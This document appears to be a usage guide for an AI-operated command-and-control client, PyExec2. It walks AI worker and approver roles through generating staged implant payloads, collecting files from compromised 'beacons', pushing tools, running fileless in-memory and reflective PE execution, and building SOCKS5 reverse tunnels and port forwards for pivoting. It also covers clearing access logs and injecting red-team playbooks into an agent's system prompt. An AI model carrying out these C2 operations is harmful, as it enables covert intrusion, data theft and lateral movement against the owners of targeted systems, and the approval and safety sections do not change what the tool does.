# PyExec2 AI Client Tutorial

`client_ai.py` is a one-shot HTTP JSON client. It uses the same control-plane action API as the Web client, but the token role determines what it may do.

## Roles and approval

- **Human/Web token**: full operator access; bypasses approval policy.
- **AI worker token**: performs C2 actions; in `per_action` mode write actions return `approval_required`.
- **AI approval token**: approves or rejects AI worker actions; cannot approve its own operations.

Server access tokens rotate on every server startup and overwrite `data/server_token.txt`, `data/ai_token.txt`, and `data/ai_approval_token.txt`. Old tokens stop working immediately. The local Web client also generates a fresh Web path token on every startup. `clients/ai/config.json` and `clients/ai/approval_config.json` can use `token_file` to read the current rotating token on every invocation; static `token` values must be updated after a server restart unless `token_file` is configured.

The AI worker cannot call approval decisions. In `per_action` mode, an AI worker action waits for an AI approver or human. Approval does not grant the worker permission to approve itself.

## Configure

Create `config.json` next to `client_ai.py`:

```json
{
  "server": "http://SERVER:61324",
  "token": "",
  "token_file": "../../data/ai_token.txt"
}
```

`token_file` is optional and is read on every client run. Point it at the server's rotating `data/ai_token.txt` (or `data/ai_approval_token.txt` for the approver) so each client run uses the current startup token. An explicit `--token` or `PYEXEC2_TOKEN` still takes precedence.

Startup prints the token files:

- Human/Web token: `data/server_token.txt`
- AI worker token: `data/ai_token.txt`
- AI approval token: `data/ai_approval_token.txt`

Typical setup:

```text
AI worker   -> clients/ai/config.json
AI approver -> clients/ai/approval_config.json
```

## Call

```bash
python3 client_ai.py --action server.status
python3 client_ai.py --action beacon.list
python3 client_ai.py --action task.create --args '{"beacon_id":"beacon_xxx","plugin":"pwd","args":{}}'
python3 client_ai.py --action task.show --args '{"task_id":"task_xxx"}'
python3 client_ai.py --wait-task task_xxx --timeout 60
python3 client_ai.py --action plugin.list --args '{"kind":"implant"}'
python3 client_ai.py --request request.json
```

All output is JSON on stdout.

Discover available actions and roles:

```bash
python3 client_ai.py --list-actions
python3 client_ai.py --action server.capabilities
```

## Plugin IDs and display names

`plugin.list` returns:

- `name`: English plugin/API ID, for example `linux/lcat`, `lmemexec`, `onboard_cpu`. Use this value in `task.create` and onboarding rules.
- `display_name`: Chinese UI label, for example `Linux 读取文件`. Do not pass `display_name` to the API.

Implant base commands such as `pwd`, `ls`, `cat`, `portfwd`, and `memexec` are resolved by the server to the matching Linux (`l*`) or Windows (`w*`) implementation.

## Approval workflow

```bash
# AI worker creates a write action
python3 client_ai.py --action task.create --args '{"beacon_id":"beacon_xxx","plugin":"pwd","args":{}}'

# AI approver checks and decides with its own token
python3 client_ai.py --config approval_config.json --pending
python3 client_ai.py --config approval_config.json --show-approval appr_xxx
python3 client_ai.py --config approval_config.json --approve appr_xxx
python3 client_ai.py --config approval_config.json --reject appr_xxx \
  --advice 'Use a narrower target scope'
```

Wait for an existing task:

```bash
python3 client_ai.py --wait-task task_xxx
```

## Payload and Beacon settings

Payload generation accepts runtime settings:

```bash
python3 client_ai.py --action payload.generate_onetime --args '{
  "listener_id":"lst_xxx",
  "name":"ai-onetime-payload",
  "fast_interval":5,
  "slow_interval":30,
  "finish_delay":5,
  "jitter":0.2,
  "max_concurrent_tasks":8
}'
```

`payload.generate_onetime` creates a fixed beacon_id/token one-time payload. Its bootstrap makes one claim request, receives the formal stage2 payload when the fixed identity is not alive, and terminates itself when the same beacon_id/token is already online.

Registration payload `max_instances` must be `1..4294967295`; there is no unlimited registration mode.

Update a live Beacon:

```bash
python3 client_ai.py --action beacon.settings --args '{
  "beacon_id":"beacon_xxx",
  "settings":{
    "fast_interval":4,
    "slow_interval":120,
    "finish_delay":3,
    "jitter":0.15,
    "max_concurrent_tasks":6,
    "current_interval":5
  }
}'
```

Protocol upgrade:

```bash
python3 client_ai.py --action protocol.upgrade --args '{
  "beacon_id":"beacon_xxx",
  "protocol":"tcp",
  "host":"127.0.0.1",
  "port":19022
}'
```

## Data plane and file management

Check the managed 61325 listener first:

```bash
python3 client_ai.py --action data_plane.get
```

Collect a target file to the server:

```bash
python3 client_ai.py --action file.collect --args '{"beacon_id":"beacon_xxx","path":"/tmp/report.txt"}'
```

Push a server artifact to a target path:

```bash
python3 client_ai.py --action file.artifact.list
python3 client_ai.py --action file.push --args '{"beacon_id":"beacon_xxx","artifact_id":"file_xxx","path":"/tmp/tool.bin"}'
```

Read data-plane access logs:

```bash
python3 client_ai.py --action data_plane.access_logs --args '{"limit":200}'
```

AI readers receive redacted log entries. Clearing logs is irreversible; only do it when explicitly requested:

```bash
python3 client_ai.py --action data_plane.access_logs.clear
```

## In-memory execution

Server artifact execution does not write the executable to the target disk:

```bash
python3 client_ai.py --action data_plane.get
python3 client_ai.py --action file.artifact.list
python3 client_ai.py --action file.memexec --args '{
  "beacon_id":"beacon_xxx",
  "artifact_id":"file_xxx",
  "compress":true,
  "timeout":60
}'
python3 client_ai.py --wait-task task_xxx --timeout 60
```

Behavior:

- Linux: ELF is decompressed in memory and executed from `os.memfd_create()` / `/proc/self/fd/<fd>` via `lmemexec`.
- Windows: PE is loaded reflectively inside the current Beacon process via `wmemexec`. It does not create a child process; custom `argv` is forwarded to the PE; PE `stdout` is captured; when the PE exits, only the PE thread exits and the Beacon process stays alive.
- The server creates an ephemeral compressed delivery artifact and one-time ticket; they are cleaned up automatically.
- Result data includes `memory_only`, `loader`, `exit_code`, `sha256`, `output`, and `timed_out`.
- `argv` may be a string or a string array; `argv0` overrides the program name; `timeout=0` means no execution timeout.

Direct target command form:

```bash
python3 client_ai.py --action task.create --args '{
  "beacon_id":"beacon_xxx",
  "plugin":"memexec",
  "args":{"path":"/tmp/program","timeout":60}
}'
```

## SOCKS5 reverse proxy

The proxy subsystem has two independent listeners and a Beacon-side reverse tunnel:

1. **SOCKS5 client listener** (default `0.0.0.0:1080`, advertised as `socks5://HOST:PORT`).
2. **Beacon reverse-tunnel listener** (default `0.0.0.0:1081`, advertised as `tcp://HOST:PORT` or `tls://HOST:PORT` when `tunnel.tls_enabled=true`).

Traffic path: SOCKS5 client -> server SOCKS5 port -> server tunnel port -> Beacon `socks` long task -> target host/port.

The Beacon side is implemented by the `socks` long-running implant plugin (`lsocks` on Linux, `wsocks` on Windows). It maintains a multiplexed PXS1 tunnel pool with HMAC session auth, heartbeats, flow control, and no on-disk state. Starting the proxy listener does not automatically create tunnels for every Beacon; start a tunnel for each Beacon that should be routable.

### Inspect state first

```bash
python3 client_ai.py --action proxy.get
python3 client_ai.py --action proxy.beacon.list
python3 client_ai.py --action proxy.beacon.status --args '{"beacon_id":"beacon_xxx"}'
python3 client_ai.py --action proxy.connection.list
python3 client_ai.py --action proxy.logs --args '{"limit":200}'
python3 client_ai.py --action proxy.logs.clear
```

Important `proxy.get` fields:

- `running`, `enabled`, `started_at`
- `socks`: listener config plus `public_url`, `username`, `password`, `password_set`, `max_connections`, `allowlist`
- `tunnel`: listener config plus `public_url`, `pool_size_per_beacon`, `max_streams_per_tunnel`, `tls_enabled`, `allowlist`
- `routing`: `mode` (`auto` or `fixed`) and `default_beacon_id`
- `limits`: stream/connection windows and `connect_timeout_seconds`
- `metrics`: `active_connections`, `active_tunnels`, `connected_beacons`, totals and byte counters
- `beacons`: per-Beacon online/connected/tunnels/active_connections/task status; Beacons marked `stashed=true` are excluded by default. Pass `include_stashed=true` to `proxy.get` / `proxy.beacon.list` only when they must be inspected explicitly.
- `connections`: active streams with `id` (`pxs_...`), `client`, `target`, `beacon_id`, `bytes_up`, `bytes_down`, `duration_seconds`
- `events`: recent proxy events (also available through `proxy.logs`)

`proxy.get` intentionally returns the full SOCKS password for both Human and AI callers as configured by the operator. Use it only when needed and do not write it to logs or unrelated reports.

### Start or reconfigure

```bash
# Start with the current saved configuration
python3 client_ai.py --action proxy.start

# Update configuration and apply immediately
python3 client_ai.py --action proxy.config.set --args '{
  "apply": true,
  "config": {
    "enabled": true,
    "socks": {
      "host": "0.0.0.0",
      "port": 1080,
      "public_host": "",
      "allowlist": ["*"],
      "auth_required": true,
      "username": "socks",
      "password": "PASSWORD",
      "max_connections": 256,
      "idle_timeout_seconds": 0
    },
    "tunnel": {
      "host": "0.0.0.0",
      "port": 1081,
      "public_host": "",
      "tls_enabled": false,
      "allowlist": ["*"],
      "pool_size_per_beacon": 2,
      "max_tunnels_per_beacon": 8,
      "max_streams_per_tunnel": 512,
      "heartbeat_seconds": 10,
      "handshake_timeout_seconds": 5,
      "idle_timeout_seconds": 60
    },
    "routing": {"mode": "auto", "default_beacon_id": ""},
    "limits": {
      "stream_window_bytes": 262144,
      "connection_window_bytes": 8388608,
      "connect_timeout_seconds": 10
    }
  }
}'

# Rotate password; omit password to generate a random one
python3 client_ai.py --action proxy.password.reset
```

Configuration notes:

- `proxy.config.set` deep-merges partial objects; `apply=true` restarts the listeners if already running and starts them only when `enabled=true`.
- SOCKS port and tunnel port must differ and must not conflict with the control listener or the data-plane listener.
- An empty allowlist or `[]` normalizes to `["*"]`; otherwise entries must be valid IP/CIDR values.
- `fixed` routing requires `default_beacon_id`.
- `proxy.stop` closes all connections and tunnels, cancels all tunnel tasks, and persists `enabled=false`.
- The Proxy Manager "Beacon Routing" table provides a per-row Start Tunnel button, which calls `proxy.beacon.start` directly. Beacons hidden via `beacon.stash` are not read into the proxy list by default.

### Start a Beacon reverse tunnel

```bash
python3 client_ai.py --action beacon.list
python3 client_ai.py --action proxy.beacon.start --args '{"beacon_id":"beacon_xxx"}'
python3 client_ai.py --action proxy.beacon.status --args '{"beacon_id":"beacon_xxx"}'
```

- `proxy.beacon.start` creates a `plugin="socks"` long-running task with server-generated `session_id`, `secret`, `tunnel_host`, `tunnel_port`, and `pool_size`. Do not hand-build `socks` plugin args.
- If a valid session already exists, the call returns `reused: true`.
- The tunnel task is intentionally long-running; it will not reach `succeeded` while the tunnel is healthy. Poll `proxy.get` or `proxy.beacon.status` until `tunnels >= 1` and `connected=true`.
- Stop only one Beacon tunnel with `proxy.beacon.stop`; other Beacons are unaffected.

### Routing

- `auto` (default): selects the connected Beacon with the fewest active streams.
- `fixed`: always use the configured default Beacon:

```bash
python3 client_ai.py --action proxy.beacon.select --args '{"mode":"fixed","beacon_id":"beacon_xxx"}'
python3 client_ai.py --action proxy.beacon.select --args '{"mode":"auto"}'
```

- Per-connection override: when SOCKS authentication is enabled, set the SOCKS username to `socks:<BeaconID>` (or `<username>:<BeaconID>` if `socks.username` was changed) and keep the normal password. When `auth_required=false`, there is no username handshake, so this per-connection hint is unavailable.
- Active TCP connections are not migrated when routing changes; disconnect and reconnect the client.

### Connect through the proxy

Use `socks.public_url`, `username`, and `password` from `proxy.get`. Do not hardcode ports or credentials.

```bash
# Standard authenticated connection
curl --socks5-hostname SERVER_IP:1080 --proxy-user 'socks:PASSWORD' http://TARGET/
```

Curl treats `:` as the username/password separator, so it may not work with the `socks:<BeaconID>` username. Use a client that can send a raw SOCKS5 username containing a colon, or use fixed routing instead.

The proxy supports IPv4, IPv6, and domain targets. Domain names are resolved by the Beacon. A client can only connect when the selected Beacon has at least one connected tunnel.

### Close connections and stop

```bash
# Close one connection
python3 client_ai.py --action proxy.connection.close --args '{"connection_id":"pxs_xxxxxxxx"}'

# Close all connections for one Beacon
python3 client_ai.py --action proxy.connection.close_all --args '{"beacon_id":"beacon_xxx"}'

# Stop one Beacon tunnel (cancels its socks long task)
python3 client_ai.py --action proxy.beacon.stop --args '{"beacon_id":"beacon_xxx"}'

# Stop the whole proxy service (disconnects everything)
python3 client_ai.py --action proxy.stop
```

### Troubleshooting

| Symptom | Check |
|---|---|
| `proxy.beacon.start` says proxy is not running | Call `proxy.get`; if `running=false`, call `proxy.start` first |
| `proxy.beacon.start` says Beacon is offline | Check `beacon.list` and only use `status=online` Beacons |
| Tunnel started but `tunnels=0` | Check `tunnel.allowlist`, network reachability from Beacon to `tunnel.public_url`, TLS CA/server certs, and the `socks` task error in `task.show` |
| SOCKS authentication fails (`proxy.socks_auth_failed`) | Verify `socks.username` / `socks.password`; Beacon-specific username format is `<username>:<BeaconID>` |
| SOCKS route fails (`proxy.socks_route_failed`) | Ensure the target Beacon has connected tunnels; in fixed mode verify `default_beacon_id`; in per-connection mode verify the Beacon ID |
| Target connect fails or times out | Check `limits.connect_timeout_seconds`, target reachability, and DNS from the Beacon |
| Connection rejected (`proxy.socks_rejected`) | Check `socks.allowlist` and `socks.max_connections` |
| Stream limit reached | Check `tunnel.max_streams_per_tunnel` and `tunnel.max_tunnels_per_beacon` |

Use `proxy.logs` or `proxy.get.events` for event names such as `proxy.tunnel_connected`, `proxy.tunnel_rejected`, `proxy.socks_auth_failed`, `proxy.socks_route_failed`, and `proxy.socks_open_failed`. `proxy.logs.clear` clears only the in-memory event list; it does not affect tunnels, active connections, config, or metrics. Write actions (`proxy.start`, `proxy.stop`, `proxy.config.set`, `proxy.password.reset`, `proxy.beacon.start/stop/select`, `proxy.connection.close/close_all`, `proxy.logs.clear`) remain subject to approval policy.

## Port forwarding

```bash
# Start a target-side TCP forward; target supports IP:port, domain:port, or URL:port
python3 client_ai.py --action task.create --args '{
  "beacon_id":"beacon_xxx",
  "plugin":"portfwd",
  "args":{"port":8888,"target":"10.0.0.5:80"}
}'

# List or stop forwards on the target
python3 client_ai.py --action task.create --args '{
  "beacon_id":"beacon_xxx",
  "plugin":"portfwd",
  "args":{"op":"list"}
}'
```

## Onboarding rules

Discover onboarding plugins:

```bash
python3 client_ai.py --action plugin.list --args '{"kind":"server"}'
```

Use the plugin's English `name` in the rule:

```bash
python3 client_ai.py --action onboard.rules.add --args '{
  "name":"CPU minimum",
  "plugin":"onboard_cpu",
  "allow_pattern":"",
  "deny_pattern":"",
  "threshold_operator":">=",
  "threshold_value":2,
  "enabled":true
}'
```

## Local Web features

The local Web client (default port 61323) provides notebooks, flowchart/topology drawing, access-log UI, browser file upload, plugin UI, approvals, and built-in AI Agent configuration. These browser features are local UI features, not control-plane C2 actions. Red-team notebooks marked as AI Skill are injected into the built-in AI Agent system prompt as playbooks.

## Safety

- Do not place tokens, large file bytes, or large Base64 blobs in model context.
- Use read-only actions first when uncertain.
- Poll `task.show` until a terminal state; never report `queued` as executed.
- `data_plane.access_logs.clear`, `file.artifact.delete`, and `beacon.clear_all` are irreversible; require explicit user authorization.
- `proxy.stop`, `proxy.config.set`, `proxy.password.reset`, `proxy.connection.close_all`, and `proxy.beacon.stop` affect live connections, tunnels, or service availability; confirm the user's intent and scope first.
- Do not expose the SOCKS password returned by `proxy.get` in persistent logs or unrelated reports.
